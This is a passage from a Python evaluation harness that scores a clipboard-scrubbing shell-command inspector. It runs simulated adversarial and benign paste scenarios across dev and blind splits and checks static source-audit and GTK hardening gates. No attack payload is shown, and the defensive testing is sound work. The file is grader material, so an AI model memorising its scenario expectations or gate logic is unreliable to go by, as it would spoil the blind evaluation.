    # 5. Static AST audit of hearthshell_clipboard.py: ZERO subprocess / os.system / os.popen
    clip_src = (BLUE_DIR / "hearthshell_clipboard.py").read_text(encoding="utf-8")
    clip_tree = ast.parse(clip_src)
    forbidden_subproc: list[str] = []
    for node in ast.walk(clip_tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name == "subprocess":
                    forbidden_subproc.append("import subprocess")
        elif isinstance(node, ast.ImportFrom):
            if node.module == "subprocess":
                forbidden_subproc.append("from subprocess")
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
            if node.func.attr in ("system", "popen", "spawnv", "execve"):
                forbidden_subproc.append(f".{node.func.attr}()")
    checks["clipboard_zero_subprocess_usage"] = (len(forbidden_subproc) == 0)

    # 6. Mock /proc + D-Bus detection for ALL 9 known clipboard managers
    with tempfile.TemporaryDirectory(prefix="hs_mock_proc_") as mock_proc:
        mp = Path(mock_proc)
        proc_fixtures = [
            ("1001", "klipper", b"/usr/bin/klipper\x00"),
            ("1002", "gpaste-daemon", b"/usr/libexec/gpaste/gpaste-daemon\x00"),
            ("1003", "copyq", b"/usr/bin/copyq\x00--start-server\x00"),
            ("1004", "xfce4-clipman", b"/usr/bin/xfce4-clipman\x00"),
            ("1005", "diodon", b"/usr/bin/diodon\x00"),
            ("1006", "parcellite", b"/usr/bin/parcellite\x00"),
            ("1007", "wl-paste", b"wl-paste\x00--watch\x00cliphist\x00store\x00"),
            ("1008", "greenclip", b"/usr/bin/greenclip\x00daemon\x00"),
        ]
        for pid_s, comm, cmdline in proc_fixtures:
            pdir = mp / pid_s
            pdir.mkdir()
            (pdir / "comm").write_text(comm + "\n", encoding="utf-8")
            (pdir / "cmdline").write_bytes(cmdline)

        detected = hs_clip.detect_linux_clipboard_managers(
            proc_root=mp,
            dbus_names=["org.kde.klipper", "org.gnome.GPaste", "com.github.hluk.copyq"],
            probe_live_dbus=False,
        )
        det_names = sorted(d.name for d in detected)
        expected_9 = sorted(spec.name for spec in hs_clip.KNOWN_CLIPBOARD_MANAGERS)
        checks["all_9_managers_detected_from_proc_dbus"] = (det_names == expected_9)
        checks["detected_manager_names"] = det_names

    # 7. Off-UI-thread daemon execution check (`inspect_async`)
    main_tid = threading.get_ident()
    done_ev = threading.Event()
    dispatched: list[bool] = []
    backend = hs_clip.VirtualDisplayClipboardBackend(mode="x11", window_focused=True)
    engine = hs_clip.HearthShellClipboardEngine(backend)
    ctrl = hs_gui.CommandInspectorController(
        engine,
        ui_dispatch=lambda fn: (dispatched.append(True), fn()),
    )
    t = ctrl.inspect_async("ls -la", on_complete=lambda _vm: done_ev.set())
    finished = done_ev.wait(timeout=5.0)
    t.join(timeout=2.0)
    checks["off_ui_thread_analysis_ok"] = bool(
        finished
        and dispatched
        and len(ctrl._analysis_thread_ids) == 1
        and ctrl._analysis_thread_ids[0] != main_tid
    )

    checks["all_passed"] = all(
        bool(checks[k])
        for k in (
            "gtk_css_provider_valid",
            "gtk_textbuffer_insert_guard_ok",
            "panel_is_gtk_box_subclass",
            "zero_set_markup_calls",
            "rs08_gtk_hooks_present",
            "clipboard_zero_subprocess_usage",
            "all_9_managers_detected_from_proc_dbus",
            "off_ui_thread_analysis_ok",
        )
    )
    return checks


def _evaluate_single_h10_scenario(sc: dict[str, Any]) -> dict[str, Any]:
    """Execute one adversarial or benign clipboard + GTK3 scenario end-to-end."""
    sid = sc["id"]
    env = sc["environment"]
    action = sc["ui_action"]
    exp = sc["expected"]
    mode = str(sc["display_backend"])  # "x11" or "wayland"

    # Build simulated clipboard managers
    sim_managers: list[hs_clip.SimulatedClipboardManager] = []
    for m in env.get("active_managers", []):
        sim_managers.append(
            hs_clip.SimulatedClipboardManager(
                name=str(m["name"]),
                detection_method=str(m.get("detection_method", "")),
                resurrect_on_clear=bool(m.get("resurrect_on_clear", False)),
            )
        )

    # Configure Wayland focus-loss injector
    lose_write_count: int | None = None
    if env.get("lose_focus_during_scrub"):
        partial_sel = env.get("partial_focus_loss_selection")
        if partial_sel == "PRIMARY":
            # CLIPBOARD takes 2 writes (sentinel + empty); write #3 is PRIMARY sentinel!
            lose_write_count = 3
        else:
            lose_write_count = 1

    if env.get("simulate_c_nul_truncation"):
        class _NulTruncVirtualBackend(hs_clip.VirtualDisplayClipboardBackend):
            """Models GTK3/C gtk_clipboard_wait_for_text() NUL-byte string truncation."""

            def read_text(
                self, selection: str, max_bytes: int = hs_clip.MAX_CLIPBOARD_BYTES
            ) -> str | None:
                res = super().read_text(selection, max_bytes=max_bytes)
                if res is None:
                    return None
                return res.split("\x00", 1)[0]

        backend: hs_clip.VirtualDisplayClipboardBackend = _NulTruncVirtualBackend(
            mode=mode,
            window_focused=bool(env.get("window_has_focus", True)),
            managers=sim_managers,
            lose_focus_on_write_count=lose_write_count,
        )
    elif env.get("simulate_delayed_resurrection_ticks"):
        class _DelayedResurrectVirtualBackend(hs_clip.VirtualDisplayClipboardBackend):
            """Models a 1-tick delayed clipboard manager resurrecting CLIPBOARD right after
            the initial post-clear readback (defeating single-pass readback verification)."""

            def __init__(self, *a: Any, **kw: Any) -> None:
                super().__init__(*a, **kw)
                self._armed_after_clear = False
                self._resurrected_once = False

            def clear_selection(self, selection: str) -> bool:
                ok = super().clear_selection(selection)
                if ok and selection == hs_clip.SELECTION_CLIPBOARD:
                    self._armed_after_clear = True
                return ok

            def read_text(
                self, selection: str, max_bytes: int = hs_clip.MAX_CLIPBOARD_BYTES
            ) -> str | None:
                res = super().read_text(selection, max_bytes=max_bytes)
                # 1 tick AFTER the first post-clear readback returns "", manager resurrects payload!
                if (
                    self._armed_after_clear
                    and not self._resurrected_once
                    and selection == hs_clip.SELECTION_CLIPBOARD
                    and res == ""
                ):
                    self._resurrected_once = True
                    for mgr in self._managers:
                        if mgr.history:
                            restored = mgr.history[0].encode("utf-8", errors="replace")
                            self.selections[hs_clip.SELECTION_CLIPBOARD] = {
                                tgt: restored for tgt in hs_clip.PLAIN_MIME_TARGETS
                            }
                            self.op_log.append(("delayed_manager_resurrect", (mgr.name, selection)))
                            break
                return res

        backend = _DelayedResurrectVirtualBackend(
            mode=mode,
            window_focused=bool(env.get("window_has_focus", True)),
            managers=sim_managers,
            lose_focus_on_write_count=lose_write_count,
        )
    else:
        backend = hs_clip.VirtualDisplayClipboardBackend(
            mode=mode,
            window_focused=bool(env.get("window_has_focus", True)),
            managers=sim_managers,
            lose_focus_on_write_count=lose_write_count,
        )

    def _seed_all() -> None:
        cb_text = str(env.get("clipboard_text", ""))
        pr_text = str(env.get("primary_text", ""))
        sec_text = str(env.get("secondary_text", ""))
        mime_payloads = env.get("mime_payloads") or {}
        mime_bytes = {k: str(v).encode("utf-8", errors="replace") for k, v in mime_payloads.items()}

        if cb_text or mime_bytes:
            backend.seed_selection(
                hs_clip.SELECTION_CLIPBOARD,
                text=cb_text if cb_text else None,
                mime_targets=mime_bytes if mime_bytes else None,
            )
        if pr_text:
            backend.seed_selection(hs_clip.SELECTION_PRIMARY, text=pr_text)
        if sec_text:
            backend.seed_selection(hs_clip.SELECTION_SECONDARY, text=sec_text)
        for cb_name, cb_val in (env.get("cut_buffers") or {}).items():
            if cb_name.startswith("CUT_BUFFER") and cb_name[10:].isdigit():
                backend.seed_cut_buffer(int(cb_name[10:]), str(cb_val).encode("utf-8", errors="replace"))

    _seed_all()

    extra_fields = action.get("extra_render_fields") or {}

    def _scenario_analyzer(raw_bytes: bytes) -> dict[str, Any]:
        rep = hs_probe.analyze_pillar_d(raw_bytes, enable_rust_worker=False)
        # Inject scenario's extra untrusted render fields (URL, filename, error_message)
        # so Pango.parse_markup validates those paths as well (CLIP_22, CLIP_23)
        if extra_fields:
            rep = dict(rep)
            iocs = dict(rep.get("extracted_iocs") or {})
            if "url" in extra_fields:
                urls = list(iocs.get("urls") or [])
                urls.append(str(extra_fields["url"]))
                iocs["urls"] = urls
            if "filename" in extra_fields:
                sp = list(iocs.get("sensitive_paths") or [])
                sp.append(str(extra_fields["filename"]))
                iocs["sensitive_paths"] = sp
            rep["extracted_iocs"] = iocs
            if "error_message" in extra_fields:
                steps = list(rep.get("plain_english_steps") or [])
                steps.append(str(extra_fields["error_message"]))
                rep["plain_english_steps"] = steps
        return rep

    engine = hs_clip.HearthShellClipboardEngine(backend)
    controller = hs_gui.CommandInspectorController(
        engine,
        analyzer_fn=_scenario_analyzer,
        ui_dispatch=lambda fn: fn(),
    )

    failures: list[str] = []
    intake_channel = str(action.get("intake_channel", "paste_button"))
    drag_blocked_ok = True

    if intake_channel == "paste_button":
        clip_res, vm = controller.handle_paste_button(async_mode=False)
    elif intake_channel == "primary_middle_click":
        clip_res, vm = controller.handle_middle_click_paste(async_mode=False)
    elif intake_channel == "drag_and_drop":
        controller.handle_drag_drop_blocked()
        drag_blocked_ok = (controller.view_model.drag_drop_blocked_count == 1)
        if not drag_blocked_ok:
            failures.append("drag_and_drop was not blocked")
        # User follows banner guidance and uses safe paste capture
        clip_res, vm = controller.handle_paste_button(async_mode=False)
    elif intake_channel == "ctrl_v":
        clip_res, vm = controller.handle_paste_shortcut("ctrl_v", async_mode=False)
    elif intake_channel == "ctrl_shift_v":
        clip_res, vm = controller.handle_paste_shortcut("ctrl_shift_v", async_mode=False)
    else:
        clip_res, vm = controller.handle_paste_button(async_mode=False)

    # Test additional intake channels if specified (CLIP_16: shift_insert, insert_text)
    additional_channels_ok = True
    for add_ch in action.get("additional_intake_channels", []):
        _seed_all()
        if add_ch == "shift_insert":
            add_res, _ = controller.handle_paste_shortcut("shift_insert", async_mode=False)
            if not add_res.scrub_verified:
                additional_channels_ok = False
                failures.append("additional channel shift_insert did not verify scrub")
        elif add_ch == "insert_text":
            add_res, _ = controller.handle_text_insert_intercept(
                str(env.get("clipboard_text", "")), async_mode=False
            )
            if not add_res.scrub_verified:
                additional_channels_ok = False
                failures.append("additional channel insert_text did not verify scrub")

    # Track Wayland focus-loss false-clean bug metric
    wayland_false_clean = False
    if mode == "wayland" and (not env.get("window_has_focus", True) or env.get("lose_focus_during_scrub")):
        if clip_res.scrub_verified or clip_res.scrub_status == hs_clip.SCRUB_STATUS_VERIFIED_EMPTY:
            wayland_false_clean = True
            failures.append("CRITICAL: Wayland focus-loss reported false-clean VERIFIED_EMPTY")

    # 1. Check initial scrub status & verified flag
    if clip_res.scrub_status != exp["initial_scrub_status"]:
        failures.append(
            f"initial_scrub_status={clip_res.scrub_status!r} != expected {exp['initial_scrub_status']!r}"
        )
    if bool(clip_res.scrub_verified) != bool(exp["initial_scrub_verified"]):
        failures.append(
            f"initial_scrub_verified={clip_res.scrub_verified} != expected {exp['initial_scrub_verified']}"
        )
    if bool(clip_res.pending_scrub_on_focus) != bool(exp["pending_scrub_on_focus"]):
        # Note: SCRUB_FAILED_STILL_PRESENT also keeps pending_scrub_on_focus=True for safety
        if clip_res.scrub_status != hs_clip.SCRUB_STATUS_FAILED_PRESENT:
            failures.append(
                f"pending_scrub_on_focus={clip_res.pending_scrub_on_focus} != expected {exp['pending_scrub_on_focus']}"
            )

    # 2. Check warning banner & substrings (checked BEFORE focus-regain clears focus warning)
    banner_combined = (
        f"{vm.clipboard_banner.headline} {vm.clipboard_banner.detail} {clip_res.user_warning}"
    ).lower()
    if exp["expect_warning_banner"]:
        if vm.clipboard_banner.severity not in (hs_clip.BANNER_WARNING, hs_clip.BANNER_CRITICAL):
            failures.append(f"Expected WARNING/CRITICAL banner, got {vm.clipboard_banner.severity!r}")
        for sub in exp.get("expect_warning_substrings", []):
            if str(sub).lower() not in banner_combined:
                failures.append(f"Expected warning substring {sub!r} missing from banner")

    # 3. Wayland focus-regain re-scrub check
    post_focus_res: hs_clip.ClipboardCaptureAndScrubResult | None = None
    if env.get("regain_focus_after_scrub"):
        backend.set_window_focus(True)
        post_focus_res = controller.handle_window_focus_in()
        if post_focus_res is None:
            failures.append("handle_window_focus_in() returned None despite pending_scrub_on_focus")
        else:
            if exp["post_focus_in_scrub_status"] and post_focus_res.scrub_status != exp["post_focus_in_scrub_status"]:
                failures.append(
                    f"post_focus_in_scrub_status={post_focus_res.scrub_status!r} != {exp['post_focus_in_scrub_status']!r}"
                )
            if (
                exp["post_focus_in_scrub_verified"] is not None
                and bool(post_focus_res.scrub_verified) != bool(exp["post_focus_in_scrub_verified"])
            ):
                failures.append(
                    f"post_focus_in_scrub_verified={post_focus_res.scrub_verified} != {exp['post_focus_in_scrub_verified']}"
                )
        vm = controller.view_model

    # 4. Final selection cleanliness verification
    for sel_req in exp.get("selections_cleared_after_final", []):
        if sel_req in (hs_clip.SELECTION_CLIPBOARD, hs_clip.SELECTION_PRIMARY, hs_clip.SELECTION_SECONDARY):
            rb_val = backend.read_text(sel_req)
            if rb_val != "":
                failures.append(f"Selection {sel_req} not empty after scrub: {rb_val!r}")
        elif sel_req == "CUT_BUFFER0..7":
            for i in range(8):
                if backend.cut_buffers[i] != b"":
                    failures.append(f"CUT_BUFFER{i} not empty after scrub")
        elif sel_req.startswith("CUT_BUFFER") and sel_req[10:].isdigit():
            idx = int(sel_req[10:])
            if backend.cut_buffers[idx] != b"":
                failures.append(f"{sel_req} not empty after scrub")

    # 5. Detected managers check
    det_mgr_names = sorted(m.name for m in clip_res.detected_managers)
    exp_mgr_names = sorted(exp.get("expected_detected_managers", []))
    if det_mgr_names != exp_mgr_names:
        failures.append(f"detected_managers={det_mgr_names} != expected {exp_mgr_names}")

    # 6. Multi-MIME divergence & PRIMARY distinct/only check
    if bool(clip_res.mime_divergence_detected) != bool(exp["expect_mime_divergence"]):
        failures.append(
            f"mime_divergence_detected={clip_res.mime_divergence_detected} != expected {exp['expect_mime_divergence']}"
        )
    primary_detected_effective = bool(
        clip_res.primary_distinct_command_detected
        or (
            clip_res.captured_selection == hs_clip.SELECTION_PRIMARY
            and clip_res.primary_text_len > 0
            and clip_res.clipboard_text_len == 0
        )
    )
    if bool(exp["expect_primary_distinct_detected"]) and not primary_detected_effective:
        failures.append(
            f"Expected PRIMARY distinct/only detection, got primary_distinct={clip_res.primary_distinct_command_detected}, "
            f"captured_selection={clip_res.captured_selection!r}"
        )

    # 7. Truncation > 256 KiB check
    if bool(exp["expect_truncated_over_256kib"]):
        if not clip_res.truncated_over_256kib or clip_res.captured_bytes_len > hs_clip.MAX_CLIPBOARD_BYTES:
            failures.append(
                f"Expected >256 KiB truncation: truncated={clip_res.truncated_over_256kib}, len={clip_res.captured_bytes_len}"
            )

    # 8. Benign zero-false-warnings check
    benign_breakage = False
    if exp.get("expect_zero_false_warnings"):
        if (
            vm.clipboard_banner.severity != hs_clip.BANNER_SAFE
            or clip_res.history_persistence_warning
            or clip_res.mime_divergence_detected
            or clip_res.primary_distinct_command_detected
            or not clip_res.scrub_verified
        ):
            benign_breakage = True
            failures.append(
                f"Benign workflow false warning/breakage: severity={vm.clipboard_banner.severity}, "
                f"scrub_verified={clip_res.scrub_verified}, mime_div={clip_res.mime_divergence_detected}"
            )

    # 9. Copy-out guard & anti-accidental-paste checks
    unconfirmed_dangerous_copyout = False
    copyout_info: dict[str, Any] = {}
    copyout_attempt = action.get("copyout_attempt")
    if copyout_attempt is not None:
        auth = engine.authorize_copy_out(
            str(copyout_attempt["text"]),
            str(copyout_attempt["verdict_tier"]),
            explicit_override_confirmed=bool(copyout_attempt.get("explicit_override_confirmed", False)),
            write_to_clipboard=True,
        )
        copyout_info["primary_attempt"] = auth.to_dict()
        if exp["expect_copyout_allowed"] is not None:
            if bool(auth.allowed) != bool(exp["expect_copyout_allowed"]):
                failures.append(
                    f"copyout allowed={auth.allowed} != expected {exp['expect_copyout_allowed']}"
                )
            if (
                str(copyout_attempt["verdict_tier"]).upper() in ("T3", "T4")
                and not copyout_attempt.get("explicit_override_confirmed", False)
                and auth.allowed
            ):
                unconfirmed_dangerous_copyout = True
        # Ensure PRIMARY was NEVER written by copy-out
        if backend.read_text(hs_clip.SELECTION_PRIMARY) != "":
            failures.append("Copy-out leaked text into PRIMARY selection")

        # Validate copy-out sanitization cleanliness when allowed or on explicit override
        def _check_sanitized_clean(s_txt: str, label: str) -> None:
            leaks = _find_raw_control_bidi_tag_leaks(s_txt)
            if leaks:
                failures.append(f"{label} copy-out leaked raw hazards: {leaks}")
            if s_txt.endswith(("\n", "\r")):
                failures.append(f"{label} copy-out retained trailing auto-exec newline")

        if auth.allowed and exp.get("expect_copyout_sanitized_clean"):
            _check_sanitized_clean(auth.sanitized_text, "authorized")
        if copyout_attempt.get("also_test_override"):
            ov_auth = engine.authorize_copy_out(
                str(copyout_attempt["text"]),
                str(copyout_attempt["verdict_tier"]),
                explicit_override_confirmed=True,
                write_to_clipboard=True,
            )
            copyout_info["override_attempt"] = ov_auth.to_dict()
            if not ov_auth.allowed:
                failures.append("Explicit T4 copy-out override was unexpectedly denied")
            else:
                _check_sanitized_clean(ov_auth.sanitized_text, "override")
            if backend.read_text(hs_clip.SELECTION_PRIMARY) != "":
                failures.append("Explicit override copy-out leaked into PRIMARY")

    # 10. Real PyGObject Pango.parse_markup() + RS-10 safety on ALL rendered ViewModel strings
    ui_validations: list[dict[str, Any]] = []
    pango_errors: list[dict[str, Any]] = []
    raw_pango_or_ctrl_leaks = 0
    max_preview_comb_run = 0
    max_visual_line_seen = 0

    for fname, fval in _collect_viewmodel_strings(vm):
        vres = _validate_rendered_ui_string(
            fval,
            fname,
            max_bytes=int(exp["expect_max_preview_bytes"]),
            max_line_chars=int(exp["expect_max_visual_line_chars"]),
        )
        ui_validations.append(vres)
        if vres["longest_line_chars"] > max_visual_line_seen:
            max_visual_line_seen = vres["longest_line_chars"]
        if fname == "safe_preview.text":
            max_preview_comb_run = vres["max_combining_mark_run"]
        if not vres["pango_parse_markup_ok"]:
            pango_errors.append(
                {"field": fname, "error": vres["pango_parse_markup_error"]}
            )
            failures.append(f"Pango.parse_markup FAILED on {fname}: {vres['pango_parse_markup_error']}")
        if vres["raw_ctrl_bidi_tag_leaks"] or vres["raw_pango_tag_found"] or vres["raw_angle_bracket_found"]:
            raw_pango_or_ctrl_leaks += 1
            failures.append(
                f"Raw UI leak on {fname}: ctrl={vres['raw_ctrl_bidi_tag_leaks']}, "
                f"pango_tag={vres['raw_pango_tag_found']}, angle={vres['raw_angle_bracket_found']}"
            )
        if vres["byte_len"] > int(exp["expect_max_preview_bytes"]):
            failures.append(f"{fname} exceeded max preview bytes ({vres['byte_len']})")
        if vres["longest_line_chars"] > int(exp["expect_max_visual_line_chars"]):
            failures.append(f"{fname} exceeded max visual line chars ({vres['longest_line_chars']})")

    # Check Zalgo bounding if expected
    if exp.get("expect_zalgo_bounded") and max_preview_comb_run > 4:
        failures.append(f"Zalgo combining marks not bounded (max_run={max_preview_comb_run} > 4)")

    # 11. White-box scenario assertions (HTML-only capture, min tier, GTK popup/copy-out, Ctrl+Shift+V, 64KiB entity trunc)
    if exp.get("expect_non_empty_capture"):
        if not clip_res.captured_text or not vm.safe_preview.raw_command_present:
            failures.append(
                f"Expected non-empty capture from clipboard/HTML, got captured_text={clip_res.captured_text!r}"
            )

    if exp.get("expect_min_tier"):
        tier_rank = {"T0": 0, "T1": 1, "T2": 2, "T3": 3, "T4": 4}
        actual_t = tier_rank.get(str(vm.verdict_hero.tier).upper(), 0)
        min_t = tier_rank.get(str(exp["expect_min_tier"]).upper(), 0)
        if actual_t < min_t:
            failures.append(
                f"verdict_hero.tier={vm.verdict_hero.tier!r} below expected min_tier={exp['expect_min_tier']!r}"
            )

    if action.get("truncation_entity_probe"):
        t_safe, t_trunc = hs_gui.sanitize_ui_text(
            str(action["truncation_entity_probe"]),
            max_bytes=hs_gui.MAX_UI_PREVIEW_BYTES,
            max_line_chars=hs_gui.MAX_UI_LINE_CHARS,
        )
        tv = _validate_rendered_ui_string(t_safe, "truncation_entity_probe")
        ui_validations.append(tv)
        if not tv["pango_parse_markup_ok"]:
            pango_errors.append({"field": "truncation_entity_probe", "error": tv["pango_parse_markup_error"]})
            failures.append(
                f"Pango.parse_markup FAILED on 64KiB truncation boundary: {tv['pango_parse_markup_error']}"
            )

    if action.get("test_gtk_popup_and_input_copyout"):
        gui_src = (BLUE_DIR / "hearthshell_gui_panel.py").read_text(encoding="utf-8")
        # 11a. input_view MUST block copy-clipboard, cut-clipboard, and populate-popup
        for req_hook in (
            'self.input_view.connect("copy-clipboard"',
            'self.input_view.connect("cut-clipboard"',
            'self.input_view.connect("populate-popup"',
        ):
            if req_hook not in gui_src:
                failures.append(f"GTK input_view missing mandatory copy-out guard hook: {req_hook}")

        # 11b. Test live _on_preview_populate_popup on GTK3 stock mnemonic labels ('Cu_t', '_Copy', '_Paste')
        class _MockMenuItem:
            def __init__(self, label: str) -> None:
                self._label = label
                self.sensitive = True

            def get_label(self) -> str:
                return self._label

            def set_sensitive(self, val: bool) -> None:
                self.sensitive = bool(val)

        class _MockMenu:
            def __init__(self, labels: list[str]) -> None:
                self._items = [_MockMenuItem(lbl) for lbl in labels]

            def get_children(self) -> list[_MockMenuItem]:
                return list(self._items)

            def remove(self, item: _MockMenuItem) -> None:
                item.sensitive = False
                if item in self._items:
                    self._items.remove(item)

        class _PanelStub:
            pass

        stub = _PanelStub()
        stub.controller = controller  # type: ignore[attr-defined]
        # Under T4 (copy_out_blocked=True): BOTH '_Copy' and 'Cu_t' must be disabled/removed
        m_t4 = _MockMenu(["Cu_t", "_Copy", "_Paste", "Select _All"])
        hs_gui.CommandInspectorPanel._on_preview_populate_popup(stub, None, m_t4)
        for it in m_t4.get_children():
            if it.get_label() in ("Cu_t", "_Copy", "_Paste") and it.sensitive:
                failures.append(
                    f"preview populate-popup left {it.get_label()!r} enabled on T4 command (mnemonic bypass)"
                )
        # Under T0 (copy_out_blocked=False): raw GTK '_Copy'/'Cu_t' must STILL be disabled/removed so
        # raw widget copy can never bypass authorize_copy_out() sanitization!
        controller.view_model.safe_preview.copy_out_blocked = False
        m_t0 = _MockMenu(["Cu_t", "_Copy", "_Paste", "Select _All"])
        hs_gui.CommandInspectorPanel._on_preview_populate_popup(stub, None, m_t0)
        for it in m_t0.get_children():
            if it.get_label() in ("Cu_t", "_Copy", "_Paste") and it.sensitive:
                failures.append(
                    f"preview populate-popup left raw {it.get_label()!r} enabled on T0 command (bypasses copy-out sanitizer)"
                )

    if action.get("test_gtk_ctrl_shift_v"):
        class _FakeKeyEvent:
            def __init__(self, state: Any, keyval: int) -> None:
                self.state = state
                self.keyval = keyval

        class _FakeCtrl:
            def __init__(self) -> None:
                self.shortcuts: list[str] = []

            def handle_paste_shortcut(self, shortcut: str = "ctrl_v", **_kw: Any) -> None:
                self.shortcuts.append(shortcut)

        class _KeyStub:
            _Gdk = Gdk
            _Gtk = Gtk

            def __init__(self) -> None:
                self.controller = _FakeCtrl()

        kstub = _KeyStub()
        ev = _FakeKeyEvent(Gdk.ModifierType.CONTROL_MASK | Gdk.ModifierType.SHIFT_MASK, Gdk.KEY_V)
        handled = hs_gui.CommandInspectorPanel._on_input_key_press(kstub, None, ev)
        if not handled or not kstub.controller.shortcuts:
            failures.append(
                "GTK _on_input_key_press failed to intercept Ctrl+Shift+V terminal paste shortcut"
            )

    # Populate a real Gtk.TextBuffer with TextTag badges to ensure zero GTK errors
    gtk_textbuf_ok = True
    try:
        tbuf = hs_gui.create_safe_preview_buffer()
        hs_gui.populate_safe_preview_buffer(tbuf, vm.safe_preview.text, vm.safe_preview.hazard_badges)
    except Exception as exc:
        gtk_textbuf_ok = False
        failures.append(f"Gtk.TextBuffer populate failed: {type(exc).__name__}: {exc}")

    return {
        "id": sid,
        "category": sc["category"],
        "is_benign": bool(sc["is_benign"]),
        "display_backend": mode,
        "passed": len(failures) == 0,
        "failures": failures,
        "initial_scrub_status": clip_res.scrub_status,
        "initial_scrub_verified": bool(clip_res.scrub_verified),
        "post_focus_scrub_status": post_focus_res.scrub_status if post_focus_res else None,
        "detected_managers": det_mgr_names,
        "mime_divergence_detected": bool(clip_res.mime_divergence_detected),
        "primary_distinct_raw": bool(clip_res.primary_distinct_command_detected),
        "captured_selection": clip_res.captured_selection,
        "wayland_false_clean": wayland_false_clean,
        "unconfirmed_dangerous_copyout": unconfirmed_dangerous_copyout,
        "benign_breakage": benign_breakage,
        "raw_pango_or_ctrl_leaks": raw_pango_or_ctrl_leaks,
        "pango_parse_markup_strings_checked": len(ui_validations),
        "pango_parse_markup_errors": pango_errors,
        "max_visual_line_chars": max_visual_line_seen,
        "max_preview_combining_run": max_preview_comb_run,
        "gtk_textbuf_ok": gtk_textbuf_ok,
        "copyout": copyout_info,
    }


def evaluate_h10_split(split_name: str, seed: int, variant: str) -> dict[str, Any]:
    """Evaluate all 32 H10 clipboard + GTK3 scenarios for one split (`dev_A`, `dev_B`, `blind_B`)."""
    corpus = clip_gen.generate_corpus(seed=seed, variant=variant)
    clip_gen.validate_inert_safety(corpus)

    results: list[dict[str, Any]] = []
    for sc in corpus["scenarios"]:
        results.append(_evaluate_single_h10_scenario(sc))

    total = len(results)
    passed = sum(1 for r in results if r["passed"])
    adv_results = [r for r in results if not r["is_benign"]]
    ben_results = [r for r in results if r["is_benign"]]
    adv_passed = sum(1 for r in adv_results if r["passed"])
    ben_passed = sum(1 for r in ben_results if r["passed"])

    by_category: dict[str, dict[str, Any]] = {}
    for r in results:
        cat = r["category"]
        entry = by_category.setdefault(cat, {"total": 0, "passed": 0, "failed_ids": []})
        entry["total"] += 1
        if r["passed"]:
            entry["passed"] += 1
        else:
            entry["failed_ids"].append(r["id"])
    for entry in by_category.values():
        entry["pass_rate_pct"] = round((entry["passed"] / entry["total"]) * 100.0, 2) if entry["total"] else 0.0

    return {
        "split": split_name,
        "seed": seed,
        "variant": variant,
        "corpus_sha256": corpus["corpus_sha256"],
        "total_scenarios": total,
        "passed_scenarios": passed,
        "failed_scenarios": total - passed,
        "pass_rate_pct": round((passed / total) * 100.0, 2) if total else 0.0,
        "adversarial_total": len(adv_results),
        "adversarial_passed": adv_passed,
        "adversarial_pass_rate_pct": round((adv_passed / len(adv_results)) * 100.0, 2) if adv_results else 0.0,
        "benign_total": len(ben_results),
        "benign_passed": ben_passed,
        "benign_breakages": sum(1 for r in ben_results if r["benign_breakage"] or not r["passed"]),
        "raw_pango_ansi_bidi_leaks": sum(r["raw_pango_or_ctrl_leaks"] for r in results),
        "pango_parse_markup_strings_checked": sum(r["pango_parse_markup_strings_checked"] for r in results),
        "pango_parse_markup_errors_count": sum(len(r["pango_parse_markup_errors"]) for r in results),
        "wayland_focus_loss_false_cleans": sum(1 for r in results if r["wayland_false_clean"]),
        "unconfirmed_dangerous_copyouts": sum(1 for r in results if r["unconfirmed_dangerous_copyout"]),
        "failed_scenario_ids": [r["id"] for r in results if not r["passed"]],
        "by_category": by_category,
        "scenarios": results,
    }


def evaluate_h10() -> dict[str, Any]:
    """Evaluate H10 across `dev_A`, `dev_B`, and `blind_B` plus GTK3 hardening checks."""
    static_and_gtk = _run_static_and_gtk_hardening_checks()
    split_reports: dict[str, dict[str, Any]] = {}
    for split_name, seed, variant in SPLITS:
        split_reports[split_name] = evaluate_h10_split(split_name, seed, variant)

    dev_b_rate = split_reports["dev_B"]["pass_rate_pct"]
    blind_b_rate = split_reports["blind_B"]["pass_rate_pct"]
    blind_variance_pp = round(abs(dev_b_rate - blind_b_rate), 2)

    total_raw_leaks = sum(s["raw_pango_ansi_bidi_leaks"] for s in split_reports.values())
    total_pango_errors = sum(s["pango_parse_markup_errors_count"] for s in split_reports.values())
    total_pango_strings = sum(s["pango_parse_markup_strings_checked"] for s in split_reports.values())
    total_wayland_false_cleans = sum(s["wayland_focus_loss_false_cleans"] for s in split_reports.values())
    total_unconfirmed_copyouts = sum(s["unconfirmed_dangerous_copyouts"] for s in split_reports.values())
    total_benign_breakages = sum(s["benign_breakages"] for s in split_reports.values())

    h10_gates = {
        "dev_A_100pct_pass": (split_reports["dev_A"]["failed_scenarios"] == 0),
        "dev_B_100pct_pass": (split_reports["dev_B"]["failed_scenarios"] == 0),
        "blind_B_100pct_pass": (split_reports["blind_B"]["failed_scenarios"] == 0),
        "blind_variance_0pp": (blind_variance_pp == 0.0),
        "zero_raw_pango_ansi_bidi_leaks": (total_raw_leaks == 0),
        "zero_pango_parse_markup_errors": (total_pango_errors == 0),
        "zero_wayland_focus_loss_false_cleans": (total_wayland_false_cleans == 0),
        "zero_unconfirmed_dangerous_copyouts": (total_unconfirmed_copyouts == 0),
        "zero_benign_workflow_breakages": (total_benign_breakages == 0),
        "gtk3_static_and_runtime_hardening_ok": bool(static_and_gtk["all_passed"]),
    }

    return {
        "verdict": "PASS" if all(h10_gates.values()) else "FAIL",
        "gates": h10_gates,
        "summary": {
            "dev_A_pass_rate_pct": split_reports["dev_A"]["pass_rate_pct"],
            "dev_B_pass_rate_pct": dev_b_rate,
            "blind_B_pass_rate_pct": blind_b_rate,
            "blind_variance_pp": blind_variance_pp,
            "total_pango_strings_validated": total_pango_strings,
            "total_pango_parse_markup_errors": total_pango_errors,
            "total_raw_pango_ansi_bidi_leaks": total_raw_leaks,
            "total_wayland_focus_loss_false_cleans": total_wayland_false_cleans,
            "total_unconfirmed_dangerous_copyouts": total_unconfirmed_copyouts,
            "total_benign_workflow_breakages": total_benign_breakages,
        },
        "gtk3_hardening_and_manager_checks": static_and_gtk,
        "splits": split_reports,
    }


# ===========================================================================
# Main Runner & Scorecard Writer
# ===========================================================================

def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        description="HearthShell Cycle 6 (Pillar E: H9 & H10) Arena Evaluation & Containment Verification"
    )
    parser.add_argument(
        "--output",
        type=Path,
        default=DEFAULT_SCORECARD_PATH,
        help="Path to write machine-readable JSON scorecard",
    )
    args = parser.parse_args(argv)

    t_start = time.perf_counter()
    h9_report = evaluate_h9()
